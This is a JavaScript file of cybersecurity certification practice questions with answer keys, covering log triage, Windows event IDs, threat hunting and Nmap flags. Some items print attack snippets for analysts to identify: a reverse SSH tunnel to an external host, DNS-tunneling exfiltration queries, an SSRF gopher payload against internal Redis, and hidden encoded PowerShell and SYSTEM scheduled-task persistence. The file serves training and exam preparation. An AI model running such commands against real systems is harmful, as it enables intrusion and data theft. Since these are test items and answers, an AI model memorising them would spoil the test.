      explanation: "Entra ID Sign-In Logs provide essential identity telemetry for spotting impossible travel, password spraying, and token replay."
    },
    {
      id: "cysa-247",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which forensic preservation best practice applies when seizing a powered-on smartphone from a suspect during an urgent insider threat or mobile malware investigation?",
      options: [
        "Enable Airplane Mode and place the device inside a shielded Faraday bag (or keep connected to portable power) to prevent remote wipe commands while preserving volatile state",
        "Immediately perform a factory reset to clear cached passwords",
        "Submerge the phone in water to cool the battery",
        "Remove the battery with a screwdriver while the screen is unlocked"
      ],
      answerIndex: 0,
      explanation: "Isolating wireless radios with Airplane Mode and a Faraday bag blocks remote MDM/cloud wipe commands from erasing evidence."
    },
    {
      id: "cysa-248",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which network security monitoring technique inspects DNS query logs for newly registered domains (domains created within the past 24–72 hours) contacted by internal hosts?",
      options: [
        "Newly Registered Domain (NRD) Threat Hunting",
        "Static Port Number Blocking",
        "Disk Defragmentation",
        "DHCP Lease Renewal"
      ],
      answerIndex: 0,
      explanation: "Threat actors frequently register fresh domains hours before launching phishing or C2 campaigns; alerting on NRDs catches infrastructure early."
    },
    {
      id: "cysa-249",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which security operations metric measures the total time from initial incident detection until the threat is fully contained so it can no longer spread or exfiltrate data?",
      options: [
        "MTTC (Mean Time to Contain)",
        "MTBF (Mean Time Between Failures)",
        "RPO (Recovery Point Objective)",
        "ARO (Annualized Rate of Occurrence)"
      ],
      answerIndex: 0,
      explanation: "MTTC tracks how rapidly SOC analysts and SOAR playbooks isolate compromised accounts and endpoints after detection."
    },
    {
      id: "cysa-250",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a scheduled task is deleted (`A scheduled task was deleted`, often seen when attackers clean up temporary persistence):",
      answers: ["4699"],
      explanation: "Event ID 4699 records scheduled task deletion (paired with 4698 for creation and 4702 for modification)."
    },
    {
      id: "cysa-251",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when Sysmon's own configuration is changed (`Sysmon config state changed`, useful for spotting attempts to blind Sysmon rules):",
      answers: ["16"],
      explanation: "Sysmon Event ID 16 logs configuration updates and rule reloads."
    },
    {
      id: "cysa-252",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a user account is disabled (`A user account was disabled`):",
      answers: ["4725"],
      explanation: "Event ID 4725 logs account disabling (paired with 4722 for enabling)."
    },
     {
      id: "cysa-253",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which discovery technique is being executed?",
      snippet: `arp.exe -a`,
      options: [
        "Enumerating Local ARP Cache to Discover Adjacent Subnet Hosts",
        "Deleting Volume Shadow Copies",
        "Clearing Windows Security Audit Logs",
        "Disabling BitLocker Drive Encryption"
      ],
      answerIndex: 0,
      explanation: "`arp -a` displays IP-to-MAC mappings of neighboring systems on the local broadcast domain without active scanning."
    },
    {
      id: "cysa-254",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "An internal workstation makes repeated HTTP POST requests to `api.telegram.org/bot.../sendDocument` every 2 minutes. What does this indicate?",
      snippet: `POST https://telegram.org HTTP/2`,
      options: [
        "C2 Beaconing and Data Exfiltration Abusing a Legitimate Cloud API",
        "Normal Windows Update Delivery",
        "Authorized Active Directory Group Policy Sync",
        "Standard ARP Broadcast Storm"
      ],
      answerIndex: 0,
      explanation: "Malware abuses legitimate SaaS APIs (Telegram, Discord, GitHub) for C2 and exfiltration because their domains are rarely blocked by default."
    },
    {
      id: "cysa-255",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux `auditd` log snippet below. Which privilege escalation or persistence action is shown?",
      snippet: `type=EXECVE msg=audit(1733350012.441:812): argc=3 a0="chown" a1="root:root" a2="/tmp/bd"`,
      options: [
        "Changing Ownership of a Hidden Binary in /tmp to Root",
        "Normal Logrotate Compression Job",
        "Authorized NTP Time Sync",
        "Read-Only Database Backup Verification"
      ],
      answerIndex: 0,
      explanation: "Changing ownership of a binary in `/tmp` to `root:root` (typically followed by `chmod u+s`) sets up a local root backdoor."
    },
    {
      id: "cysa-256",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "A scheduled task runs `powershell.exe -NoP -NonI -W Hidden -Enc JABz...` at startup. Why do attackers combine these flags?",
      options: [
        "To skip profile scripts, run non-interactively with no visible window, and obfuscate commands in Base64",
        "To speed up Windows Update downloads over Wi-Fi",
        "To compress NTFS hard drive partitions",
        "To enable BitLocker TPM boot verification"
      ],
      answerIndex: 0,
      explanation: "`-NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand` conceals execution while evading plaintext command-line rules."
    },
    {
      id: "cysa-257",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique modifies CLSID entries in `HKCU\\Software\\Classes\\CLSID` so a malicious DLL loads whenever a legitimate app invokes that COM object?",
      options: [
        "Component Object Model (COM) Hijacking",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Windows checks `HKCU` before `HKLM` for COM registrations, letting user-level CLSID entries hijack legitimate COM calls."
    },
    {
      id: "cysa-258",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records GUI application launches and window focus events inside `NTUSER.DAT\\...\\Explorer\\FeatureUsage`?",
      options: [
        "Windows FeatureUsage (AppSwitched / ShowJumpView) Registry Artifacts",
        "Hosts File",
        "Print Spooler Queue",
        "DNS Resolver Cache"
      ],
      answerIndex: 0,
      explanation: "Windows 10/11 `FeatureUsage` registry keys track application execution counts and timestamps for forensic timelines."
    },
    {
      id: "cysa-259",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "What does a high 'Vulnerability Reopen Rate'—where previously closed CVEs reappear in later scans—typically indicate?",
      options: [
        "Teams are redeploying outdated golden VM/container images or experiencing configuration drift",
        "Data center cooling efficiency is degrading",
        "Network switch backplane bandwidth is saturated",
        "Employee badge readers are out of sync"
      ],
      answerIndex: 0,
      explanation: "High reopen rates occur when teams spin up new instances from unpatched base templates or roll back changes."
    },
    {
      id: "cysa-260",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A file upload endpoint checks only the client-supplied `Content-Type: image/jpeg` header without checking magic bytes or disabling script execution. What is the risk?",
      options: [
        "Unrestricted File Upload Leading to Web Shell Remote Code Execution",
        "ARP Table Exhaustion",
        "BGP Route Hijacking",
        "DNS Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Attackers easily spoof `Content-Type` headers to upload `.php` or `.aspx` web shells and execute server-side code."
    },
    {
      id: "cysa-261",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which AWS CloudTrail API event indicates an attacker disabled or deleted cloud audit logging to evade detection?",
      options: [
        "StopLogging or DeleteTrail",
        "DescribeInstances",
        "ListBuckets",
        "GetCallerIdentity"
      ],
      answerIndex: 0,
      explanation: "`StopLogging` and `DeleteTrail` are high-severity defense evasion events in AWS CloudTrail that require immediate alerting."
    },
    {
      id: "cysa-262",
      domain: "Incident Response",
      type: "mc",
      prompt: "What is the proper eradication action after discovering an attacker gained root on a Linux server and planted rogue SSH keys and modified binaries?",
      options: [
        "Rebuild from a known-good hardened image, restore clean data, rotate all secrets/keys, and patch the entry vector",
        "Delete the cron job and leave the compromised OS in production",
        "Reboot the server without rotating database passwords",
        "Disable SSH logging to stop alerts"
      ],
      answerIndex: 0,
      explanation: "Once root-level tampering occurs, rebuilding from a trusted golden image and rotating exposed credentials ensures clean eradication."
    },
    {
      id: "cysa-263",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which hunting technique inspects X.509 certificate fields (such as self-signed random CNs) and TLS handshake fingerprints to detect C2 servers?",
      options: [
        "TLS Certificate Anomaly & JA3/JA4 Fingerprint Hunting",
        "Static MAC Address Filtering",
        "Disk Defragmentation",
        "DHCP Lease Renewal"
      ],
      answerIndex: 0,
      explanation: "Programmatically generated TLS certificates and JA3/JA4 client fingerprints expose C2 infrastructure inside encrypted traffic."
    },
    {
      id: "cysa-264",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SOC artifact defines step-by-step triage checks, containment actions, and escalation paths for a specific alert type?",
      options: [
        "Incident Response Playbook / Standard Operating Procedure (SOP)",
        "Network Cable Patch Schedule",
        "Hardware Depreciation Ledger",
        "Software License Purchase Order"
      ],
      answerIndex: 0,
      explanation: "Standardized playbooks ensure rapid, consistent alert triage and containment across Tier 1 and Tier 2 analysts."
    },
    {
      id: "cysa-265",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a scheduled task is updated (`A scheduled task was updated`):",
      answers: ["4702"],
      explanation: "Event ID 4702 records modifications to existing scheduled tasks (paired with 4698 for creation and 4699 for deletion)."
    },
    {
      id: "cysa-266",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when an Alternate Data Stream is created (`FileCreateStreamHash`):",
      answers: ["15"],
      explanation: "Sysmon Event ID 15 logs Alternate Data Stream (ADS) creation and hashes, catching hidden payloads and Mark-of-the-Web bypasses."
    },
    {
      id: "cysa-267",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a new local security group is created (`A security-enabled local group was created`):",
      answers: ["4731"],
      explanation: "Event ID 4731 logs creation of new local security groups (while 4727 logs global security groups)."
    },
        {
      id: "cysa-268",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which discovery technique is being executed?",
      snippet: `systeminfo.exe`,
      options: [
        "Enumerating OS Version, Architecture, and Installed Hotfixes for Privilege Escalation",
        "Deleting Volume Shadow Copies",
        "Clearing Windows Security Audit Logs",
        "Disabling BitLocker Drive Encryption"
      ],
      answerIndex: 0,
      explanation: "`systeminfo` outputs OS build numbers and missing KB hotfixes used to spot local kernel privilege-escalation vulnerabilities."
    },
    {
      id: "cysa-269",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "An internal host sends DNS TXT queries to `v1.exfil.example.net` every 2 seconds with long random subdomain strings. What is this?",
      snippet: `query=4b65793a38393132.v1.exfil.example.net type=TXT`,
      options: [
        "DNS Tunneling Data Exfiltration",
        "Normal Windows Time Synchronization",
        "Authorized Active Directory Group Policy Refresh",
        "Standard ARP Broadcast"
      ],
      answerIndex: 0,
      explanation: "Hex- or Base32-encoded data chunks embedded in high-frequency subdomain labels indicate DNS tunneling exfiltration."
    },
    {
      id: "cysa-270",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Linux web server log snippet below. Which vulnerability is being exploited?",
      snippet: `GET /api/preview?url=http://127.0.0 HTTP/1.1`,
      options: [
        "Server-Side Request Forgery (SSRF) Targeting Localhost Internal Services",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Supplying `127.0.0.1` or `localhost` in a URL fetch parameter tricks the server into accessing internal admin interfaces blocked from the internet."
    },
    {
      id: "cysa-271",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `schtasks.exe /create /tn Updater /tr C:\\ProgramData\\up.exe /sc onlogon /ru SYSTEM`. What is occurring?",
      options: [
        "Scheduled Task Persistence Running with SYSTEM Privileges at User Logon",
        "Local Disk Defragmentation",
        "Standard DHCP IP Lease Renewal",
        "Authorized DNS Zone Transfer"
      ],
      answerIndex: 0,
      explanation: "`schtasks /create` with `/ru SYSTEM` creates a persistent scheduled task executing with full `NT AUTHORITY\\SYSTEM` privileges."
    },
    {
      id: "cysa-272",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique involves an adversary abusing Windows Accessibility features (replacing `sethc.exe` Sticky Keys or `utilman.exe` with `cmd.exe`) to launch a SYSTEM shell from the Windows lock screen?",
      options: [
        "Event Triggered Execution: Accessibility Features (Sticky Keys Backdoor)",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "Replacing `sethc.exe` or setting an Image File Execution Options (IFEO) debugger registry key spawns a SYSTEM command prompt at the login screen."
    },
    {
      id: "cysa-273",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records evidence of executed programs—including full file path, execution timestamp, and file size—inside the `SYSTEM` registry hive under `Bam` or `Dam` (`Background Activity Moderator`)?",
      options: [
        "BAM / DAM Registry Keys",
        "Hosts File",
        "Print Spooler Queue",
        "DNS Resolver Cache"
      ],
      answerIndex: 0,
      explanation: "Windows BAM/DAM keys under `CurrentControlSet\\Services\\bam\\State\\UserSettings` store exact last-run timestamps for executed binaries."
    },
    {
      id: "cysa-274",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability scanning approach compares installed software packages on a host against vendor security advisories without sending intrusive network exploit payloads?",
      options: [
        "Passive / Credentialed Configuration & Package Inventory Check",
        "Full-Scale Denial of Service Stress Test",
        "Physical Lockpicking Audit",
        "Social Engineering Vishing Campaign"
      ],
      answerIndex: 0,
      explanation: "Checking package versions via authenticated credentials safely identifies missing security patches without risking service crashes."
    },
    {
      id: "cysa-275",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web security scan flags that an application accepts serialized Java or Python `pickle` objects from an untrusted HTTP cookie without integrity signing. What is the critical risk?",
      options: [
        "Insecure Deserialization Leading to Remote Code Execution (RCE)",
        "ARP Table Exhaustion",
        "BGP Route Hijacking",
        "DNS Cache Poisoning"
      ],
      answerIndex: 0,
      explanation: "Deserializing untrusted binary or `pickle` payloads allows attackers to execute arbitrary code on the application server."
    },
    {
      id: "cysa-276",
      domain: "Incident Response",
      type: "mc",
      prompt: "During an incident involving a compromised Windows workstation, an analyst captures network traffic showing SMB (`TCP 445`) connection attempts from that workstation to 40 other internal workstations. Which attack phase is active?",
      options: [
        "Internal Lateral Movement / SMB Enumeration",
        "Initial External Reconnaissance",
        "Post-Incident Lessons Learned",
        "Backup Tape Archiving"
      ],
      answerIndex: 0,
      explanation: "Workstations rarely initiate SMB connections to dozens of peer workstations; this indicates lateral scanning or worm/ransomware propagation."
    },
    {
      id: "cysa-277",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which containment action should be taken first if an analyst confirms an active malicious container is mining cryptocurrency and scanning internal Kubernetes APIs inside a production cluster?",
      options: [
        "Isolate the pod via NetworkPolicy, cordon/drain the node if host compromise is suspected, capture container logs/image digest, and revoke its ServiceAccount token",
        "Delete the entire production Kubernetes cluster immediately",
        "Disable all Kubernetes audit logging",
        "Expose the Kubernetes API server publicly on 0.0.0.0/0"
      ],
      answerIndex: 0,
      explanation: "Applying a deny-all NetworkPolicy and revoking the pod's ServiceAccount token stops lateral API abuse while preserving forensic evidence."
    },
    {
      id: "cysa-278",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which detection engineering concept tests existing SIEM and EDR alerts by safely simulating real MITRE ATT&CK techniques (such as Atomic Red Team tests) to verify whether alerts fire as expected?",
      options: [
        "Detection Validation / Breach and Attack Simulation (BAS)",
        "Disk Defragmentation",
        "DHCP Lease Renewal",
        "Static MAC Address Filtering"
      ],
      answerIndex: 0,
      explanation: "Continuous detection validation ensures SIEM rules and EDR sensors actually trigger on adversary techniques before a real attack occurs."
    },
    {
      id: "cysa-279",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SOC metric measures the average time elapsed from incident detection until full service restoration and recovery are completed?",
      options: [
        "MTTR (Mean Time to Recover / Resolve)",
        "MTTD (Mean Time to Detect)",
        "MTBF (Mean Time Between Failures)",
        "ARO (Annualized Rate of Occurrence)"
      ],
      answerIndex: 0,
      explanation: "MTTR tracks end-to-end remediation and recovery speed once a security incident is identified."
    },
    {
      id: "cysa-280",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a Kerberos service ticket validation or logon occurs with Kerberos (`Logon Type 3` + Kerberos package, paired with 4624):",
      answers: ["4624"],
      explanation: "Event ID 4624 with `Authentication Package: Kerberos` records successful Kerberos network logons."
    },
    {
      id: "cysa-281",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a DNS query (`DNSEvent`, useful for mapping suspicious domains back to the exact executable):",
      answers: ["22"],
      explanation: "Sysmon Event ID 22 logs DNS queries alongside the initiating process executable path."
    },
    {
      id: "cysa-282",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a new global security group is created (`A security-enabled global group was created`):",
      answers: ["4727"],
      explanation: "Event ID 4727 logs creation of new global security groups (while 4731 logs local security groups)."
    },
    {
      id: "cysa-283",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the Windows command-line telemetry below. Which discovery technique is being executed?",
      snippet: `tasklist.exe /svc`,
      options: [
        "Enumerating Running Processes and Hosted Windows Services (Spotting AV/EDR Agents)",
        "Deleting Volume Shadow Copies",
        "Clearing Windows Security Audit Logs",
        "Disabling BitLocker Drive Encryption"
      ],
      answerIndex: 0,
      explanation: "`tasklist /svc` maps active processes to running Windows services so attackers can identify installed EDR/antivirus defenses."
    },
    {
      id: "cysa-284",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "An internal server initiates outbound SSH connections (`TCP 22`) to an external IP (`198.51.100.88`) using `-R 8080:10.10.5.20:3389`. What is occurring?",
      snippet: `ssh -N -R 8080:10.10.5.20:3389 user@198.51.100.88`,
      options: [
        "Reverse SSH Port Forwarding Tunnel Exposing Internal RDP to an External C2 Host",
        "Normal Linux Package Manager Update",
        "Authorized NTP Clock Synchronization",
        "Standard ARP Address Resolution"
      ],
      answerIndex: 0,
      explanation: "Remote SSH port forwarding (`-R`) binds a port on the external attacker server that tunnels directly back to internal RDP (`3389`), bypassing inbound firewalls."
    },
    {
      id: "cysa-285",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Review the HTTP access log entry below from a web application. Which vulnerability is being exploited?",
      snippet: `GET /api/export?url=gopher://127.0.0.1:6379/_SET%20ssh_key... HTTP/1.1`,
      options: [
        "Server-Side Request Forgery (SSRF) Using the gopher:// Protocol to Pivot to Internal Redis",
        "Cross-Site Request Forgery (CSRF)",
        "Clickjacking",
        "SYN Flood"
      ],
      answerIndex: 0,
      explanation: "Attackers use `gopher://` in SSRF flaws to send raw TCP payloads to unauthenticated internal services like Redis (`6379`) or Memcached."
    },
    {
      id: "cysa-286",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst spots `rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";document.write();...` in EDR process logs. What technique is this?",
      options: [
        "Signed Binary Proxy Execution via rundll32.exe and mshtml Scriptlet",
        "Local Disk Defragmentation",
        "Standard DHCP IP Lease Renewal",
        "Authorized DNS Zone Transfer"
      ],
      answerIndex: 0,
      explanation: "Chaining `rundll32.exe` with `mshtml` executes obfuscated JavaScript/VBScript in memory under a trusted Windows binary."
    },
    {
      id: "cysa-287",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which MITRE ATT&CK technique describes an adversary registering a malicious AppInit_DLLs entry in `HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows` so every user-mode process loading `user32.dll` automatically loads the attacker's DLL?",
      options: [
        "Boot or Logon Autostart Execution: AppInit DLLs",
        "DNS Cache Poisoning",
        "ARP Spoofing",
        "VLAN Hopping"
      ],
      answerIndex: 0,
      explanation: "`AppInit_DLLs` forces user-mode processes to load specified DLLs on startup (mitigated by Secure Boot and signed-DLL enforcement)."
    },
    {
      id: "cysa-288",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "Which Windows forensic artifact records evidence of executed programs—including SHA-1 hashes, execution timestamps, and full paths—inside `NTUSER.DAT` under `Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\OpenSavePidlMRU`?",
      options: [
        "OpenSaveMRU / LastVisitedMRU Registry Artifacts",
        "Hosts File",
        "Print Spooler Queue",
        "DNS Resolver Cache"
      ],
      answerIndex: 0,
      explanation: "`OpenSavePidlMRU` tracks files opened or saved via standard Windows Open/Save dialog boxes, proving user file interaction."
    },
    {
      id: "cysa-289",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management concept prioritizes fixing flaws listed in CISA's Known Exploited Vulnerabilities (KEV) catalog before higher-CVSS flaws that have zero known exploits in the wild?",
      options: [
        "Active Exploitation Intelligence Prioritization (KEV / Threat-Led Remediation)",
        "Alphabetical Vendor Sorting",
        "Security Through Obscurity",
        "Random Host Selection"
      ],
      answerIndex: 0,
      explanation: "Confirmed active exploitation in the wild outweighs theoretical CVSS base scores when triaging remediation queues."
    },
    {
      id: "cysa-290",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "A web security scan flags that an application's HTTP response sets `Set-Cookie: session_id=abc123; Path=/` without `SameSite=Lax` or `SameSite=Strict`. Which vulnerability becomes easier to exploit?",
      options: [
        "Cross-Site Request Forgery (CSRF)",
        "Buffer Overflow",
        "ARP Cache Poisoning",
        "BGP Route Hijacking"
      ],
      answerIndex: 0,
      explanation: "Setting `SameSite=Strict` or `Lax` stops browsers from sending session cookies on cross-site requests initiated by malicious third-party pages."
    },
    {
      id: "cysa-291",
      domain: "Incident Response",
      type: "mc",
      prompt: "During a cloud breach investigation in AWS, an analyst suspects an attacker escalated privileges by attaching an administrator policy to an existing IAM role. Which CloudTrail event name confirms this action?",
      options: [
        "AttachRolePolicy or PutRolePolicy",
        "GetObject",
        "DescribeSubnets",
        "ListRegions"
      ],
      answerIndex: 0,
      explanation: "`AttachRolePolicy` and `PutRolePolicy` grant new IAM permissions to roles and are critical privilege-escalation indicators in CloudTrail."
    },
     {
      id: "cysa-292",
      domain: "Incident Response",
      type: "mc",
      prompt: "Which post-incident security improvement converts newly discovered attacker TTPs, custom malware hashes, and C2 domains from a resolved breach into permanent SIEM rules, EDR blocks, and firewall signatures?",
      options: [
        "Threat Intelligence Feedback Loop / Detection Hardening",
        "Disk Defragmentation",
        "DHCP Lease Renewal",
        "Static MAC Address Filtering"
      ],
      answerIndex: 0,
      explanation: "Feeding incident IOCs and TTPs back into defensive tooling ensures the same adversary campaign cannot re-enter undetected."
    },
    {
      id: "cysa-293",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which SIEM correlation pattern detects Kerberoasting by monitoring Windows Security Event ID 4769 (`A Kerberos service ticket was requested`) for anomalous ticket encryption types?",
      options: [
        "Service Ticket Requests Using Legacy RC4 Encryption (0x17) for Accounts with SPNs",
        "Standard AES-256 TGT Renewals During Business Hours",
        "Failed Local Console Logons from Kiosk Terminals",
        "Scheduled Antivirus Definition Updates"
      ],
      answerIndex: 0,
      explanation: "Kerberoasting tools request RC4-encrypted (`0x17`) service tickets because RC4 hashes crack orders of magnitude faster offline than AES."
    },
    {
      id: "cysa-294",
      domain: "Security Operations & Logs",
      type: "mc",
      prompt: "Which network traffic anomaly occurs when an internal host sends hundreds of TCP SYN packets across sequential ports (`1–1024`) on an adjacent internal server within two seconds?",
      options: [
        "Internal Horizontal / Vertical Port Reconnaissance Scan",
        "Normal NTP Clock Synchronization",
        "Authorized Active Directory Group Policy Sync",
        "Standard DHCP IP Lease Renewal"
      ],
      answerIndex: 0,
      explanation: "Rapid sequential SYN probes across multiple ports on an internal server indicate post-compromise internal reconnaissance."
    },
    {
      id: "cysa-295",
      domain: "Threat Hunting & IOCs",
      type: "mc",
      prompt: "During a threat hunt, an analyst inspects Windows services and discovers a service binary running from `cmd.exe /c echo ... > \\\\.\\pipe\\...` or a random 8-character executable name in `C:\\Windows\\`. Which lateral movement tool creates temporary random services like this?",
      options: [
        "PsExec / Impacket smbexec / Cobalt Strike Lateral Execution",
        "Windows Disk Cleanup Utility",
        "Microsoft Edge Browser Updater",
        "Print Spooler Queue Manager"
      ],
      answerIndex: 0,
      explanation: "Tools like PsExec and Cobalt Strike upload a temporary service binary and register a random service name (logged in Event ID 7045) for remote execution."
    },
    {
      id: "cysa-296",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which vulnerability management concept uses automated static analysis of Terraform, CloudFormation, or Kubernetes YAML manifests in Git repositories before cloud infrastructure is deployed?",
      options: [
        "Infrastructure as Code (IaC) Security Scanning",
        "Dynamic Web Fuzzing",
        "Live Memory Forensics",
        "Physical Rack Auditing"
      ],
      answerIndex: 0,
      explanation: "IaC scanning catches public S3 buckets, open `0.0.0.0/0` security groups, and wildcard IAM roles before resources are provisioned."
    },
    {
      id: "cysa-297",
      domain: "Vulnerability Management",
      type: "mc",
      prompt: "Which HTTP security header prevents browsers from leaking sensitive URL query parameters (such as password reset tokens or session IDs) inside the `Referer` header when a user clicks an external link?",
      options: [
        "Referrer-Policy: no-referrer / strict-origin-when-cross-origin",
        "X-Frame-Options: DENY",
        "Access-Control-Allow-Origin: *",
        "Cache-Control: public"
      ],
      answerIndex: 0,
      explanation: "A strict `Referrer-Policy` stops browsers from sending full path and query-string URLs to third-party domains."
    },
    {
      id: "cysa-298",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID logged when a Kerberos service ticket is requested (`A Kerberos service ticket was requested` — final CySA+ event check):",
      answers: ["4769"],
      explanation: "Event ID 4769 records TGS service ticket requests on Domain Controllers."
    },
    {
      id: "cysa-299",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Sysmon Event ID generated when a process creates a file (`FileCreate` — quick speed check):",
      answers: ["11"],
      explanation: "Sysmon Event ID 11 records newly created files on monitored endpoints."
    },
    {
      id: "cysa-300",
      domain: "Windows Event Triage",
      type: "recall",
      prompt: "Type the Windows Security Event ID generated when the Security audit log is cleared (`The audit log was cleared` — final CySA+ check):",
      answers: ["1102"],
      explanation: "Event ID 1102 alerts whenever the Windows Security audit log is wiped."
    },
     { id: "cysa-rec-d2", domain: "Vulnerability Management", type: "recall", prompt: "Type the four-letter acronym for an inventory list of third-party software components and dependencies.", answers: ["sbom"], explanation: "An SBOM (Software Bill of Materials) lists all libraries and packages inside an application to track supply-chain risk." },
    { id: "cysa-rec-d3", domain: "Incident Response and Management", type: "recall", prompt: "Type the three-letter acronym for the process used to identify the underlying cause of an incident.", answers: ["rca"], explanation: "RCA (Root Cause Analysis) uncovers why an incident occurred so permanent fixes can prevent recurrence." },
    { id: "cysa-rec-d4", domain: "Reporting and Communication", type: "recall", prompt: "Type the four-letter incident metric measuring the average time it takes to detect a threat.", answers: ["mttd"], explanation: "MTTD (Mean Time to Detect) tracks the average elapsed time between compromise and alert detection." }

    
    

  ],

  "PT0-003": [
    {
      id: "pen-1",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform service/version detection on open ports:",
      answers: ["-sV"],
      explanation: "The `-sV` flag probes open ports to determine the exact service name and software version running."
    },
    {
      id: "pen-2",
      domain: "Network Scanning",
      type: "mc",
      prompt: "You run the command below during an internal engagement. What does the `-Pn` flag instruct Nmap to do?",
      snippet: `nmap -sS -Pn -p 445,3389 10.10.20.0/24`,
      options: [
        "Skip host discovery (treat all targets as online)",
        "Output results in grepable format",
        "Perform a full TCP connect scan",
        "Disable DNS resolution only"
      ],
      answerIndex: 0,
      explanation: "`-Pn` skips ICMP/ping host discovery so firewalls blocking ping probes don't stop Nmap from scanning the target ports."
    },
    {
      id: "pen-3",
      domain: "Attacks & Exploits",
      type: "recall",
      prompt: "Type the Nmap flag used to run a TCP SYN (half-open) stealth scan:",
      answers: ["-sS"],
      explanation: "`-sS` sends a SYN packet and tears down the handshake with RST after receiving SYN-ACK without completing a full TCP connection."
    },
      {
      id: "pen-4",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform OS fingerprinting/detection:",
      answers: ["-O"],
      explanation: "The `-O` flag (capital O) analyzes TCP/IP stack responses to fingerprint the target's operating system."
    },
    {
      id: "pen-5",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to scan all 65,535 TCP ports:",
      answers: ["-p-"],
      explanation: "`-p-` is shorthand for `-p 1-65535`, instructing Nmap to scan every TCP port rather than only the top 1,000."
    },
    {
      id: "pen-6",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to run default NSE (Nmap Scripting Engine) scripts:",
      answers: ["-sC"],
      explanation: "`-sC` executes safe default enumeration scripts (equivalent to `--script=default`)."
    },
    {
      id: "pen-7",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a UDP port scan:",
      answers: ["-sU"],
      explanation: "`-sU` scans UDP ports such as DNS (53), SNMP (161), and DHCP (67/68)."
    },
    {
      id: "pen-8",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag that enables aggressive scanning (OS detection, version detection, script scanning, and traceroute):",
      answers: ["-A"],
      explanation: "`-A` combines `-O`, `-sV`, `-sC`, and `--traceroute` into one noisy, comprehensive scan flag."
    },
    {
      id: "pen-9",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Before launching any active scans against a client's infrastructure, which document must be signed to legally authorize testing and define exact IP ranges and off-limits systems?",
      options: [
        "Rules of Engagement (RoE) / Statement of Work (SOW)",
        "Service Level Agreement (SLA)",
        "Memorandum of Understanding (MOU)",
        "Business Impact Analysis (BIA)"
      ],
      answerIndex: 0,
      explanation: "The Rules of Engagement (RoE) and SOW define authorized scope, testing windows, and written legal permission."
    },
    {
      id: "pen-10",
      domain: "Engagement Management",
      type: "mc",
